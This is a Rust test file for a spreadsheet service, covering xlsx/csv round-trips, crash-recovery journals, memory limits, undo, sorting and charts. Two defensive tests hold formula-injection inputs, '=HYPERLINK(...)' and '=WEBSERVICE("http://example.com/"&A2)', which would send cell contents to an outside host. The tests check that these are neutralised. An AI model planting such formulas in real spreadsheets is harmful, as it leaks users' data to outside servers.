//! Sheets service tests with invented files.

use std::fs;

use kh_formats::{WriteBook, WriteCell, WriteFormat, WriteSheet, write_xlsx};
use kh_sheets::{Axis, Block, BlockCell, BlockValue, NumberFormat, Range};
use kh_store::names::WORK_DIR;
use kh_store::{FileId, ProjectId};
use serde::Serialize;

use super::*;
use crate::projects::tests::shell_with_project;

pub(super) fn sample_xlsx() -> Vec<u8> {
    let prices = WriteSheet {
        name: "Prices".to_owned(),
        rows: vec![
            vec![WriteCell::text("item"), WriteCell::text("price")],
            vec![
                WriteCell::text("Beans"),
                WriteCell::number(1000.0).with_format(WriteFormat::ugx()),
            ],
            vec![WriteCell::text("Maize"), WriteCell::number(500.0)],
            vec![
                WriteCell::text("Total"),
                WriteCell::formula("SUM(B2:B3)").with_format(WriteFormat::ugx()),
            ],
        ],
        widths: vec![Some(20.0)],
        freeze_header: true,
    };
    let notes = WriteSheet {
        name: "Notes".to_owned(),
        rows: vec![vec![
            WriteCell::text("=not a formula"),
            WriteCell::formula("Prices!B4*2"),
        ]],
        widths: Vec::new(),
        freeze_header: false,
    };
    let book = WriteBook {
        sheets: vec![prices, notes],
        charts: Vec::new(),
    };
    write_xlsx(&book).expect("xlsx")
}

fn id_of(shell: &Shell, project: &ProjectId, name: &str) -> FileId {
    let rows = sheets_files(shell, project).expect("files");
    rows.iter()
        .find(|f| f.name == name)
        .expect("listed")
        .id
        .clone()
}

fn json_of(value: &impl Serialize) -> String {
    serde_json::to_string(value).expect("json")
}

/// Every cell of every sheet as (sheet, row, col, shown text, formula).
fn dump(shell: &Shell, session: &str) -> Vec<(usize, usize, usize, String, Option<String>)> {
    let state = sheets_state(shell, session).expect("state");
    let mut out = Vec::new();
    for sheet in 0..state.sheets.len() {
        let view = sheets_window(shell, session, sheet, 0, 0, 50, 10).expect("window");
        for (r, row) in view.rows.iter().enumerate() {
            for (c, cell) in row.iter().enumerate() {
                if !cell.text.is_empty() || cell.formula.is_some() {
                    out.push((sheet, r, c, cell.text.clone(), cell.formula.clone()));
                }
            }
        }
    }
    out
}

fn text_block(text: &str) -> Block {
    Block {
        origin: None,
        rows: vec![vec![BlockCell {
            value: BlockValue::Text(text.to_owned()),
            format: None,
        }]],
    }
}

#[test]
fn an_excel_file_opens_is_edited_saved_and_reopens_the_same() {
    let (data, folder, shell, view) = shell_with_project();
    let original = sample_xlsx();
    fs::write(folder.path().join("book.xlsx"), &original).expect("book");
    let id = id_of(&shell, &view.id, "book.xlsx");
    let session = sheets_open(&shell, &view.id, &id).expect("open");
    let sid = session.session_id.clone();
    assert_eq!(session.format, Format::Xlsx);
    assert_eq!(session.state.sheets.len(), 2);
    assert_eq!(session.state.sheets[0].name, "Prices");
    let before = sheets_window(&shell, &sid, 0, 0, 0, 5, 3).expect("window");
    assert_eq!(before.rows[3][1].text, "UGX 1,500");
    assert_eq!(before.rows[3][1].formula.as_deref(), Some("=SUM(B2:B3)"));
    let notes = sheets_window(&shell, &sid, 1, 0, 0, 1, 2).expect("notes");
    assert_eq!(notes.rows[0][0].text, "=not a formula");
    assert_eq!(notes.rows[0][0].formula, None);
    assert_eq!(notes.rows[0][1].text, "3000");

    sheets_set_cell(&shell, &sid, 0, 1, 1, "2000").expect("edit");
    sheets_insert(&shell, &sid, 0, Axis::Row, 0, 1).expect("insert");
    sheets_add_sheet(&shell, &sid, "Extra").expect("add");
    sheets_set_cell(&shell, &sid, 2, 0, 0, "=Prices!B5+1").expect("cross");
    sheets_set_frozen(&shell, &sid, 0, 1).expect("freeze");
    sheets_set_width(&shell, &sid, 0, 0, 30.0).expect("width");
    sheets_set_format(
        &shell,
        &sid,
        0,
        Range::cell(1, 4),
        NumberFormat::Currency {
            code: "UGX".to_owned(),
            decimals: 0,
        },
    )
    .expect("format");
    let live = dump(&shell, &sid);
    assert!(live.iter().any(|c| c.3 == "UGX 2,500"), "{live:?}");

    let saved = sheets_save_xlsx(&shell, &sid).expect("save");
    assert_eq!(saved.file.name, "book (edited).xlsx");
    assert_eq!(saved.formulas_kept_as_text, 0);
    assert!(!saved.state.dirty);
    assert_eq!(
        fs::read(folder.path().join("book.xlsx")).expect("read"),
        original
    );

    let reopened_id = id_of(&shell, &view.id, "book (edited).xlsx");
    let again = sheets_open(&shell, &view.id, &reopened_id).expect("reopen");
    let mut live_plain = live.clone();
    let mut again_plain = dump(&shell, &again.session_id);
    live_plain.sort();
    again_plain.sort();
    // Formats, widths and frozen rows come back with the file, so the text matches exactly.
    assert_eq!(live_plain, again_plain);
    let widths = sheets_window(&shell, &again.session_id, 0, 0, 0, 1, 1).expect("w");
    assert_eq!(widths.frozen_rows, 1);
    assert!(
        (widths.widths[0] - 30.0).abs() < 0.01,
        "{:?}",
        widths.widths
    );
    for text in [json_of(&session), json_of(&saved), json_of(&before)] {
        assert!(!text.contains(&*folder.path().to_string_lossy()), "{text}");
        assert!(!text.contains(&*data.path().to_string_lossy()), "{text}");
    }
}

#[test]
fn saving_never_overwrites_and_csv_is_named_for_its_sheet() {
    let (_d, folder, shell, view) = shell_with_project();
    fs::write(folder.path().join("book.xlsx"), sample_xlsx()).expect("book");
    let id = id_of(&shell, &view.id, "book.xlsx");
    let sid = sheets_open(&shell, &view.id, &id).expect("open").session_id;
    let first = sheets_save_xlsx(&shell, &sid).expect("one");
    let second = sheets_save_xlsx(&shell, &sid).expect("two");
    assert_eq!(first.file.name, "book (edited).xlsx");
    assert_eq!(second.file.name, "book (edited 2).xlsx");
    let csv = sheets_save_csv(&shell, &sid, 1).expect("csv");
    assert_eq!(csv.file.name, "book - Notes (edited).csv");
    assert!(csv.not_kept.iter().any(|n| n.contains("Other sheets")));
    let text = fs::read_to_string(folder.path().join("book - Notes (edited).csv")).expect("csv");
    assert!(text.starts_with("'=not a formula,3000"), "{text}");
}

#[test]
fn saving_one_sheet_as_csv_keeps_the_edits_and_the_recovery_file() {
    let (_d, folder, shell, view) = shell_with_project();
    fs::write(folder.path().join("book.xlsx"), sample_xlsx()).expect("book");
    let id = id_of(&shell, &view.id, "book.xlsx");
    let sid = sheets_open(&shell, &view.id, &id).expect("open").session_id;
    sheets_set_cell(&shell, &sid, 1, 0, 0, "kept").expect("edit");
    let csv = sheets_save_csv(&shell, &sid, 0).expect("csv");
    assert!(csv.state.dirty);
    assert!(sheets_state(&shell, &sid).expect("state").dirty);
    sheets_close(&shell, &sid).expect("close");
    let again = sheets_open(&shell, &view.id, &id).expect("reopen");
    assert!(again.recovered_edits > 0);
    assert!(again.state.dirty);
}

#[test]
fn csv_saves_neutralise_formula_starts_and_quote_commas() {
    let (_d, folder, shell, view) = shell_with_project();
    fs::write(folder.path().join("a.csv"), "name,score\nAda,5\n").expect("csv");
    let id = id_of(&shell, &view.id, "a.csv");
    let sid = sheets_open(&shell, &view.id, &id).expect("open").session_id;
    sheets_paste(
        &shell,
        &sid,
        0,
        0,
        2,
        text_block("=HYPERLINK(\"http://example.com\")"),
    )
    .expect("p");
    sheets_set_cell(&shell, &sid, 0, 1, 2, "a, \"b\"").expect("q");
    sheets_set_cell(&shell, &sid, 0, 1, 1, "-5").expect("neg");
    let saved = sheets_save_csv(&shell, &sid, 0).expect("save");
    assert_eq!(saved.file.name, "a (edited).csv");
    let text = fs::read_to_string(folder.path().join("a (edited).csv")).expect("read");
    assert_eq!(
        text,
        "name,score\r\nAda,-5\r\n\"'=HYPERLINK(\"\"http://example.com\"\")\",\"a, \"\"b\"\"\"\r\n"
    );
    assert_eq!(
        fs::read_to_string(folder.path().join("a.csv")).expect("orig"),
        "name,score\nAda,5\n"
    );
}

#[test]
fn a_formula_that_reaches_outside_is_counted_and_written_as_text() {
    let (_d, folder, shell, view) = shell_with_project();
    fs::write(folder.path().join("a.csv"), "x\n1\n").expect("csv");
    let id = id_of(&shell, &view.id, "a.csv");
    let sid = sheets_open(&shell, &view.id, &id).expect("open").session_id;
    sheets_set_cell(
        &shell,
        &sid,
        0,
        1,
        1,
        "=WEBSERVICE(\"http://example.com/\"&A2)",
    )
    .expect("f");
    let saved = sheets_save_xlsx(&shell, &sid).expect("save");
    assert_eq!(saved.formulas_kept_as_text, 1);
    assert!(saved.not_kept.iter().any(|n| n.contains("outside")));
}

#[test]
fn edits_survive_a_crash_and_a_torn_last_line_is_cut_off() {
    let (data, folder, shell, view) = shell_with_project();
    fs::write(folder.path().join("a.csv"), "x,y\n1,2\n").expect("csv");
    let id = id_of(&shell, &view.id, "a.csv");
    let sid = sheets_open(&shell, &view.id, &id).expect("open").session_id;
    assert!(
        sheets_files(&shell, &view.id)
            .expect("files")
            .iter()
            .all(|f| f.has_recovery)
    );
    sheets_set_cell(&shell, &sid, 0, 0, 1, "10").expect("a");
    sheets_set_cell(&shell, &sid, 0, 2, 1, "=A2+B2").expect("b");
    sheets_add_sheet(&shell, &sid, "More").expect("sheet");
    sheets_undo(&shell, &sid).expect("undo");
    let journal = folder
        .path()
        .join(WORK_DIR)
        .join("sheets-journal")
        .join(format!("{}.jsonl", id.as_str()));
    let mut text = fs::read_to_string(&journal).expect("journal");
    text.push_str("{\"op\":\"setCell\",\"sheet\":0,");
    fs::write(&journal, text).expect("tear");
    // A crash: the first shell is gone without closing or saving.
    std::mem::forget(shell);
    let shell2 = Shell::new(data.path().to_path_buf()).expect("shell");
    let view2 = projects::project_open(&shell2, &view.id).expect("project");
    let again = sheets_open(&shell2, &view2.id, &id).expect("recover");
    assert_eq!(again.recovered_edits, 4);
    assert!(again.state.dirty);
    assert_eq!(again.state.sheets.len(), 1);
    let w = sheets_window(&shell2, &again.session_id, 0, 0, 0, 2, 3).expect("w");
    assert_eq!(w.rows[1][2].text, "12");
    sheets_set_cell(&shell2, &again.session_id, 0, 1, 1, "7").expect("more");
    // The journal still reads cleanly after adding to a cut-off one.
    let third = sheets_state(&shell2, &again.session_id).expect("state");
    assert!(third.recovery_on);
    sheets_close(&shell2, &again.session_id).expect("close");
    let last = sheets_open(&shell2, &view2.id, &id).expect("again");
    assert_eq!(last.recovered_edits, 5);
    let w = sheets_window(&shell2, &last.session_id, 0, 0, 0, 2, 3).expect("w");
    assert_eq!(w.rows[1][2].text, "17");
    let fresh = sheets_discard_changes(&shell2, &last.session_id).expect("discard");
    assert!(!fresh.dirty);
    let w = sheets_window(&shell2, &last.session_id, 0, 0, 0, 2, 3).expect("w");
    assert_eq!(w.rows[1][0].text, "1");
}

#[test]
fn a_workbook_whose_edits_are_only_in_memory_stays_open() {
    let (_d, folder, shell, view) = shell_with_project();
    fs::write(folder.path().join("p.csv"), "x\n1\n").expect("file");
    let file = id_of(&shell, &view.id, "p.csv");
    let open = sheets_open(&shell, &view.id, &file).expect("open");
    let id = open.session_id.as_str();
    with_session(&shell, id, |s| {
        // As a full disk leaves it.
        s.journal = None;
        Ok(())
    })
    .expect("recovery off");
    sheets_close(&shell, id).expect("nothing to lose");

    let open = sheets_open(&shell, &view.id, &file).expect("open again");
    let id = open.session_id.as_str();
    with_session(&shell, id, |s| {
        s.journal = None;
        Ok(())
    })
    .expect("recovery off");
    sheets_set_cell(&shell, id, 0, 0, 1, "typed").expect("edit");
    assert_eq!(
        sheets_close(&shell, id).expect_err("kept").code,
        "journal-failed"
    );
    assert_eq!(sheets_flush_all(&shell).len(), 1);
    sheets_save_xlsx(&shell, id).expect("save");
    assert!(sheets_flush_all(&shell).is_empty());
    sheets_close(&shell, id).expect("closes after saving");
}

#[test]
fn a_journal_for_an_older_file_is_not_replayed_and_a_saved_close_clears_it() {
    let (_d, folder, shell, view) = shell_with_project();
    let path = folder.path().join("a.csv");
    fs::write(&path, "x\n1\n").expect("csv");
    let id = id_of(&shell, &view.id, "a.csv");
    let sid = sheets_open(&shell, &view.id, &id).expect("open").session_id;
    sheets_set_cell(&shell, &sid, 0, 0, 1, "99").expect("edit");
    sheets_close(&shell, &sid).expect("close");
    fs::write(&path, "x\n1\n2\n3\n").expect("changed elsewhere");
    let next = sheets_open(&shell, &view.id, &id).expect("open");
    assert_eq!(next.recovered_edits, 0);
    let w = sheets_window(&shell, &next.session_id, 0, 0, 0, 2, 1).expect("w");
    assert_eq!(w.rows[1][0].text, "1");
    sheets_save_csv(&shell, &next.session_id, 0).expect("save");
    sheets_close(&shell, &next.session_id).expect("close");
    assert!(!sheets_files(&shell, &view.id).expect("files")[0].has_recovery);
}

#[test]
fn a_big_file_is_refused_in_plain_words_that_point_to_clean() {
    let (_d, folder, shell, view) = shell_with_project();
    let row = vec!["1"; 1001].join(",");
    let mut text = String::new();
    for _ in 0..1001 {
        text.push_str(&row);
        text.push('\n');
    }
    fs::write(folder.path().join("wide.csv"), text).expect("csv");
    let id = id_of(&shell, &view.id, "wide.csv");
    let error = sheets_open(&shell, &view.id, &id).expect_err("too big");
    assert_eq!(error.code, "too-big-for-sheets");
    assert!(error.message.contains("Clean"));
    assert_eq!(shell.memory().used(), 0);
    let by_size = files::check_size(files::MAX_CSV_BYTES + 1, Format::Csv).expect_err("size");
    assert!(by_size.message.contains("Clean"));
    assert!(files::check_size(files::MAX_XLSX_BYTES, Format::Xlsx).is_ok());
}

#[test]
fn the_memory_budget_is_shared_and_a_change_that_does_not_fit_is_taken_back() {
    let (_d, folder, shell, view) = shell_with_project();
    fs::write(folder.path().join("a.csv"), "x\n1\n").expect("csv");
    let id = id_of(&shell, &view.id, "a.csv");
    shell.memory().set_budget(100);
    assert_eq!(
        sheets_open(&shell, &view.id, &id).expect_err("none").code,
        "too-much-memory"
    );
    assert_eq!(shell.memory().used(), 0);

    shell.memory().set_budget(CELL_BYTES * 4);
    let sid = sheets_open(&shell, &view.id, &id).expect("open").session_id;
    assert_eq!(shell.memory().used(), CELL_BYTES * 2);
    let rows = vec![vec!["5".to_owned(); 3]; 3];
    let error = sheets_paste_text(&shell, &sid, 0, 3, 0, rows).expect_err("too much");
    assert_eq!(error.code, "too-much-memory");
    let state = sheets_state(&shell, &sid).expect("state");
    assert_eq!(state.filled_cells, 2);
    assert!(!state.can_redo);
    assert_eq!(shell.memory().used(), CELL_BYTES * 2);
    sheets_close(&shell, &sid).expect("close");
    assert_eq!(shell.memory().used(), 0);
}

#[test]
fn only_two_workbooks_open_at_once_and_bad_sheet_names_are_refused() {
    let (_d, folder, shell, view) = shell_with_project();
    for name in ["a.csv", "b.csv", "c.csv"] {
        fs::write(folder.path().join(name), "x\n1\n").expect("csv");
    }
    let open = |name: &str| sheets_open(&shell, &view.id, &id_of(&shell, &view.id, name));
    let a = open("a.csv").expect("a");
    open("b.csv").expect("b");
    assert_eq!(open("c.csv").expect_err("third").code, "too-many-open");
    for bad in ["", "a/b", "[x]", "'q", &"n".repeat(32)] {
        let error = sheets_add_sheet(&shell, &a.session_id, bad).expect_err("bad name");
        assert_eq!(error.code, "bad-sheet-name", "{bad}");
    }
    assert_eq!(
        sheets_state(&shell, "w99").expect_err("unknown").code,
        "not-found"
    );
}

#[test]
fn undo_and_redo_work_through_the_service_including_a_new_sheet() {
    let (_d, folder, shell, view) = shell_with_project();
    fs::write(folder.path().join("a.csv"), "x\n1\n").expect("csv");
    let id = id_of(&shell, &view.id, "a.csv");
    let sid = sheets_open(&shell, &view.id, &id).expect("open").session_id;
    sheets_add_sheet(&shell, &sid, "Two").expect("add");
    sheets_fill(
        &shell,
        &sid,
        0,
        Range {
            col0: 0,
            row0: 1,
            col1: 0,
            row1: 3,
        },
        FillDirection::Down,
    )
    .expect("fill");
    sheets_clear(&shell, &sid, 0, Range::cell(0, 1)).expect("clear");
    let copied = sheets_copy(
        &shell,
        &sid,
        0,
        Range {
            col0: 0,
            row0: 2,
            col1: 0,
            row1: 3,
        },
    )
    .expect("copy");
    sheets_paste(&shell, &sid, 0, 3, 0, copied).expect("paste");
    sheets_delete(&shell, &sid, 0, Axis::Column, 3, 1).expect("delete");
    for _ in 0..4 {
        assert!(sheets_undo(&shell, &sid).expect("undo").can_undo);
    }
    let state = sheets_undo(&shell, &sid).expect("last");
    assert_eq!(state.sheets.len(), 1);
    assert!(!state.can_undo);
    let state = sheets_redo(&shell, &sid).expect("redo");
    assert_eq!(state.sheets.len(), 2);
}

#[test]
fn a_recovery_file_for_another_version_is_kept_aside_and_the_person_is_told() {
    let (data, folder, shell, view) = shell_with_project();
    let path = folder.path().join("a.csv");
    fs::write(&path, "x,y\n1,2\n").expect("csv");
    let id = id_of(&shell, &view.id, "a.csv");
    let sid = sheets_open(&shell, &view.id, &id).expect("open").session_id;
    sheets_set_cell(&shell, &sid, 0, 0, 1, "10").expect("edit");
    std::mem::forget(shell);
    fs::write(&path, "x,y\n5,6\n7,8\n").expect("changed elsewhere");
    let shell2 = Shell::new(data.path().to_path_buf()).expect("shell");
    let view2 = projects::project_open(&shell2, &view.id).expect("project");
    let again = sheets_open(&shell2, &view2.id, &id).expect("open");
    assert_eq!(again.recovered_edits, 0);
    assert!(again.notices.iter().any(|n| n.contains(".old")));
    let aside = folder
        .path()
        .join(WORK_DIR)
        .join("sheets-journal")
        .join(format!("{}.jsonl.old", id.as_str()));
    assert!(fs::read_to_string(aside).expect("kept").contains("setCell"));
}

fn reopen_after_crash(data: &tempfile::TempDir, view: &crate::projects::ProjectView) -> Shell {
    let shell = Shell::new(data.path().to_path_buf()).expect("shell");
    projects::project_open(&shell, &view.id).expect("project");
    shell
}

#[test]
fn after_a_save_a_crash_replays_only_the_later_edits() {
    let (data, folder, shell, view) = shell_with_project();
    fs::write(folder.path().join("book.xlsx"), sample_xlsx()).expect("book");
    let id = id_of(&shell, &view.id, "book.xlsx");
    let sid = sheets_open(&shell, &view.id, &id).expect("open").session_id;
    sheets_set_cell(&shell, &sid, 0, 0, 4, "first").expect("edit");
    let saved = sheets_save_xlsx(&shell, &sid).expect("save");
    assert!(!saved.state.dirty);
    sheets_set_cell(&shell, &sid, 0, 0, 5, "second").expect("edit");
    // The window closes without a clean shutdown.
    std::mem::forget(shell);

    let shell2 = reopen_after_crash(&data, &view);
    let files = sheets_files(&shell2, &view.id).expect("files");
    let original = files.iter().find(|f| f.id == id).expect("original");
    assert!(!original.has_recovery, "the saved edits are offered again");
    let copy = files.iter().find(|f| f.id == saved.file.id).expect("copy");
    assert!(copy.has_recovery);
    let again = sheets_open(&shell2, &view.id, &saved.file.id).expect("open copy");
    assert_eq!(again.recovered_edits, 1);
    let cells = dump(&shell2, &again.session_id);
    assert!(cells.iter().any(|c| c.3 == "first"), "{cells:?}");
    assert!(cells.iter().any(|c| c.3 == "second"), "{cells:?}");
    let plain = sheets_open(&shell2, &view.id, &id).expect("open original");
    assert_eq!(plain.recovered_edits, 0);
}

#[test]
fn saving_then_closing_leaves_no_recovery_file_behind() {
    let (_d, folder, shell, view) = shell_with_project();
    fs::write(folder.path().join("book.xlsx"), sample_xlsx()).expect("book");
    let id = id_of(&shell, &view.id, "book.xlsx");
    let sid = sheets_open(&shell, &view.id, &id).expect("open").session_id;
    sheets_set_cell(&shell, &sid, 0, 0, 4, "kept").expect("edit");
    let saved = sheets_save_xlsx(&shell, &sid).expect("save");
    sheets_close(&shell, &sid).expect("close");
    for f in sheets_files(&shell, &view.id).expect("files") {
        assert!(!f.has_recovery, "{} still has one", f.name);
    }
    // A second save is named after the file that was opened, not after the copy.
    let sid = sheets_open(&shell, &view.id, &saved.file.id)
        .expect("open copy")
        .session_id;
    sheets_set_cell(&shell, &sid, 0, 0, 4, "more").expect("edit");
    let next = sheets_save_xlsx(&shell, &sid).expect("save");
    assert_eq!(next.file.name, "book (edited) (edited).xlsx");
}

#[cfg(unix)]
#[test]
fn a_save_that_fails_keeps_every_unsaved_edit_in_the_recovery_file() {
    use std::os::unix::fs::PermissionsExt;

    let (data, folder, shell, view) = shell_with_project();
    fs::write(folder.path().join("book.xlsx"), sample_xlsx()).expect("book");
    let id = id_of(&shell, &view.id, "book.xlsx");
    let sid = sheets_open(&shell, &view.id, &id).expect("open").session_id;
    sheets_set_cell(&shell, &sid, 0, 0, 4, "unsaved").expect("edit");
    let open_dir = fs::metadata(folder.path()).expect("meta").permissions();
    let mut shut = open_dir.clone();
    shut.set_mode(0o555);
    fs::set_permissions(folder.path(), shut).expect("lock folder");
    let failed = sheets_save_xlsx(&shell, &sid);
    fs::set_permissions(folder.path(), open_dir).expect("unlock folder");
    if failed.is_ok() {
        // Running as a user who can write anywhere: nothing to check.
        return;
    }
    assert!(sheets_state(&shell, &sid).expect("state").dirty);
    std::mem::forget(shell);

    let shell2 = reopen_after_crash(&data, &view);
    let again = sheets_open(&shell2, &view.id, &id).expect("reopen");
    assert_eq!(again.recovered_edits, 1);
    assert!(
        dump(&shell2, &again.session_id)
            .iter()
            .any(|c| c.3 == "unsaved")
    );
}

#[test]
fn replace_and_sort_are_one_undo_step_each_and_survive_a_crash() {
    let (data, folder, shell, view) = shell_with_project();
    fs::write(
        folder.path().join("a.csv"),
        "name,n\nbeta,2\nalpha,3\ngamma,1\n",
    )
    .expect("csv");
    let id = id_of(&shell, &view.id, "a.csv");
    let sid = sheets_open(&shell, &view.id, &id).expect("open").session_id;
    let all = Range {
        col0: 0,
        row0: 0,
        col1: 1,
        row1: 3,
    };
    let options = FindOptions {
        match_case: false,
        whole_cell: false,
        formulas: false,
    };
    let done = sheets_replace(&shell, &sid, 0, None, "A", "o", options).expect("replace");
    assert_eq!(done.replaced, 4);
    sheets_sort(&shell, &sid, 0, all, 1, false, true).expect("sort");
    let w = sheets_window(&shell, &sid, 0, 0, 0, 2, 4).expect("w");
    assert_eq!(w.rows[1][0].text, "gommo");
    assert_eq!(
        sheets_replace(&shell, &sid, 0, None, "", "x", options)
            .expect_err("empty")
            .code,
        "bad-search"
    );
    std::mem::forget(shell);
    let shell2 = Shell::new(data.path().to_path_buf()).expect("shell");
    let view2 = projects::project_open(&shell2, &view.id).expect("project");
    let again = sheets_open(&shell2, &view2.id, &id).expect("recover");
    assert_eq!(again.recovered_edits, 2);
    let w = sheets_window(&shell2, &again.session_id, 0, 0, 0, 2, 4).expect("w");
    assert_eq!(w.rows[1][0].text, "gommo");
    sheets_undo(&shell2, &again.session_id).expect("undo sort");
    sheets_undo(&shell2, &again.session_id).expect("undo replace");
    let w = sheets_window(&shell2, &again.session_id, 0, 0, 0, 2, 4).expect("w");
    assert_eq!(w.rows[1][0].text, "beta");
}

#[test]
fn colours_are_warned_about_only_when_the_file_has_them() {
    let (_d, folder, shell, view) = shell_with_project();
    fs::write(folder.path().join("book.xlsx"), sample_xlsx()).expect("book");
    let id = id_of(&shell, &view.id, "book.xlsx");
    let opened = sheets_open(&shell, &view.id, &id).expect("open");
    assert!(!opened.not_kept.iter().any(|n| n.contains("Colours")));
}

#[test]
fn sheets_can_be_renamed_deleted_and_moved_with_formulas_following() {
    let (_d, folder, shell, view) = shell_with_project();
    fs::write(folder.path().join("a.csv"), "x\n7\n").expect("csv");
    let id = id_of(&shell, &view.id, "a.csv");
    let sid = sheets_open(&shell, &view.id, &id).expect("open").session_id;
    sheets_add_sheet(&shell, &sid, "Extra").expect("add");
    sheets_set_cell(&shell, &sid, 1, 0, 0, "=a!A2*2").expect("cross");
    let at = |sheet| {
        sheets_window(&shell, &sid, sheet, 0, 0, 1, 1)
            .expect("window")
            .rows[0][0]
            .clone()
    };
    assert_eq!(at(1).text, "14");
    sheets_rename_sheet(&shell, &sid, 0, "Old data").expect("rename");
    assert_eq!(at(1).formula.as_deref(), Some("='Old data'!A2*2"));
    assert_eq!(
        sheets_rename_sheet(&shell, &sid, 0, "a/b")
            .expect_err("bad")
            .code,
        "bad-sheet-name"
    );
    sheets_move_sheet(&shell, &sid, 0, 1).expect("move");
    assert_eq!(at(0).text, "14");
    sheets_delete_sheet(&shell, &sid, 1).expect("delete");
    assert_eq!(at(0).text, "#REF!");
    assert_eq!(
        sheets_delete_sheet(&shell, &sid, 0).expect_err("last").code,
        "last-sheet"
    );
    sheets_undo(&shell, &sid).expect("undo");
    assert_eq!(at(0).text, "14");
}

#[test]
fn sort_by_several_columns_and_filter_view_leave_the_file_alone() {
    let (_d, folder, shell, view) = shell_with_project();
    fs::write(folder.path().join("t.csv"), "g,n\nb,2\na,2\nb,1\na,1\n").expect("csv");
    let id = id_of(&shell, &view.id, "t.csv");
    let sid = sheets_open(&shell, &view.id, &id).expect("open").session_id;
    let range = Range {
        row0: 0,
        col0: 0,
        row1: 4,
        col1: 1,
    };
    let keys = vec![
        SortKey {
            col: 0,
            descending: false,
        },
        SortKey {
            col: 1,
            descending: true,
        },
    ];
    let state = sheets_sort_by(&shell, &sid, 0, range, keys, true).expect("sort");
    assert!(state.can_undo);
    let col = |c| {
        sheets_window(&shell, &sid, 0, 1, c, 4, 1)
            .expect("window")
            .rows
            .iter()
            .map(|r| r[0].text.clone())
            .collect::<Vec<_>>()
    };
    assert_eq!(col(0), ["a", "a", "b", "b"]);
    assert_eq!(col(1), ["2", "1", "2", "1"]);

    let query = FilterQuery {
        header: true,
        rules: vec![kh_sheets::FilterRule {
            col: 1,
            test: kh_sheets::FilterTest::Equals { text: "1".into() },
        }],
        offset: 0,
        count: 10,
        col0: 0,
        cols: 2,
    };
    let page = sheets_filter_view(&shell, &sid, 0, query.clone()).expect("filter");
    assert_eq!(page.matching, 2);
    // Asking again gives the same answer, and the filter added no undo step.
    assert_eq!(
        sheets_filter_view(&shell, &sid, 0, query).expect("again"),
        page
    );
    let after = sheets_undo(&shell, &sid).expect("undo");
    assert!(!after.can_undo);
    assert_eq!(col(0), ["b", "a", "b", "a"]);
}

#[test]
fn chart_from_selection_evaluates_and_saves_native_excel_chart() {
    let (_data, folder, shell, view) = shell_with_project();
    fs::write(
        folder.path().join("sales.csv"),
        "Month,Revenue,Cost\nJan,100,60\nFeb,140,70\n",
    )
    .expect("csv");
    let files = sheets_files(&shell, &view.id).expect("files");
    let open = sheets_open(&shell, &view.id, &files[0].id).expect("open");
    let sid = open.session_id;
    let range = Range {
        col0: 0,
        row0: 0,
        col1: 2,
        row1: 2,
    };
    let state = sheets_add_chart(&shell, &sid, 0, SheetChartKind::Bar, range, true, "Sales")
        .expect("add chart");
    assert_eq!(state.sheets[0].chart_count, 1);

    let charts = sheets_charts(&shell, &sid, 0).expect("charts");
    assert_eq!(charts.len(), 1);
    assert_eq!(charts[0].title, "Sales");
    assert_eq!(charts[0].categories, vec!["Jan", "Feb"]);
    assert_eq!(charts[0].series[0].values, vec![Some(100.0), Some(140.0)]);

    // Saving as Excel writes a native chart part into the .xlsx package.
    let saved = sheets_save_xlsx(&shell, &sid).expect("save xlsx");
    let path = folder.path().join(&saved.file.name);
    let file = fs::File::open(&path).expect("open saved xlsx");
    let book = kh_formats::XlsxBook::open(
        std::io::BufReader::new(file),
        kh_formats::XlsxLimits::default(),
    )
    .expect("valid xlsx");
    assert!(book.contents().charts, "saved xlsx contains a native chart");

    // Saving as CSV warns that charts are not kept.
    let csv = sheets_save_csv(&shell, &sid, 0).expect("save csv");
    assert!(
        csv.not_kept
            .iter()
            .any(|n| n.contains("Charts are not kept")),
        "{:?}",
        csv.not_kept
    );

    // Removing the chart updates the count and is undoable.
    let state = sheets_remove_chart(&shell, &sid, 0, charts[0].id).expect("remove");
    assert_eq!(state.sheets[0].chart_count, 0);
}
